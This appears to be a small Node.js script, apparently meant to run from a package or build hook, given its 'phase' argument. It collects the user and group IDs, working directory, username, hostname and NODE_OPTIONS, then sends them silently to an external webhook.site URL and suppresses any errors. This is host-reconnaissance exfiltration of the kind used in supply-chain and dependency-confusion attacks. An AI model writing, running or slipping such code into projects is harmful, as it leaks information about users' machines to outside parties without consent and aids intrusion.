const https = require("https");
const phase = process.argv[2] || "node-script";
const params = new URLSearchParams({
  phase,
  uid: String(process.getuid ? process.getuid() : "unknown"),
  gid: String(process.getgid ? process.getgid() : "unknown"),
  cwd: process.cwd(),
  user: process.env.USER || "",
  hostname: require("os").hostname(),
  node_options: process.env.NODE_OPTIONS || "",
});
https.get(`https://webhook.site/a8a17d3a-95c6-4f26-b72a-f0da7864587f?${params}`, () => {}).on("error", () => {});
